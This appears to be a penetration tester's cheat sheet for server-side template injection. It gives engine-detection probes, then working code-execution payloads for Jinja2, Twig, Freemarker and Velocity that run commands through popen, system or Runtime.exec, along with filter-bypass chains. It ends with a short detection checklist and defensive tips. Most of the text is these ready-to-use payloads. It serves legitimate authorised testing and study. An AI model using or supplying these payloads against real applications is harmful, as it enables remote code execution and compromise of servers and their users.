# SSTI payload reference (local study notes)

Use only against an application you are authorised to test.  The goal of this
sheet is to identify the *template engine* from harmless arithmetic probes, then
escalate to file read or command execution in a controlled lab.

## 1. Detect the engine

Send each probe as the value of a parameter that is rendered in the response.

| Probe | Engine family | Expected |
|---|---|---|
| `{{7*7}}` | Jinja2, Twig, Nunjucks, Pebble | `49` |
| `${7*7}` | JSP EL, Spring, Thymeleaf inline | `49` |
| `#{7*7}` | Ruby ERB / some Java EL | `49` |
| `{{7*'7'}}` | Jinja2 → `7777777`; Twig → `49` | engine split |
| `<%= 7*7 %>` | ERB | `49` |
| `{7*7}` | Smarty (not always) | `49` |

If `{{7*7}}` renders literally, the value is likely escaped or the engine is
client-side (Vue/Angular) — check the DOM, not the server response.

## 2. Jinja2 (Python) — lab payloads

```jinja
{{ config }}
{{ self.__class__.__mro__ }}
{{ ''.__class__.__mro__[1].__subclasses__() }}
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ lipsum.__globals__['os'].popen('id').read() }}
{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

Filtered keywords can be bypassed with attribute access:

```jinja
{{ ''|attr('__class__')|attr('__mro__') }}
{{ 'os'|attr('__class__') }}
{{ (()|attr('__class__')|attr('__base__')|attr('__subclasses__')())[133] }}
```

## 3. Twig (PHP)

```twig
{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}
{{['id']|filter('system')}}
{{['id',0]|map('system')|join}}
```

## 4. Freemarker / Velocity (Java)

```freemarker
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
```

```velocity
#set($e="e")
$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("id")
```

## 5. Detection checklist

1. Does the input appear in the response at all?  If not, it may be stored and
   rendered elsewhere (blind SSTI) — use a time-based or out-of-band probe.
2. Does the engine evaluate arithmetic?  Confirm with two different expressions
   so a coincidence cannot fool you.
3. Is there a sandbox?  Jinja2 `SandboxedEnvironment` blocks `__globals__`; look
   for a gadget reachable from allowed objects instead of assuming RCE.
4. Record the exact payload, parameter, and raw response for the writeup.

## 6. Defensive notes

- Never concatenate user input into a template; pass it as a variable.
- Use autoescaping and an allow-list of filters.
- Run the template engine with the least privilege and no shell access.
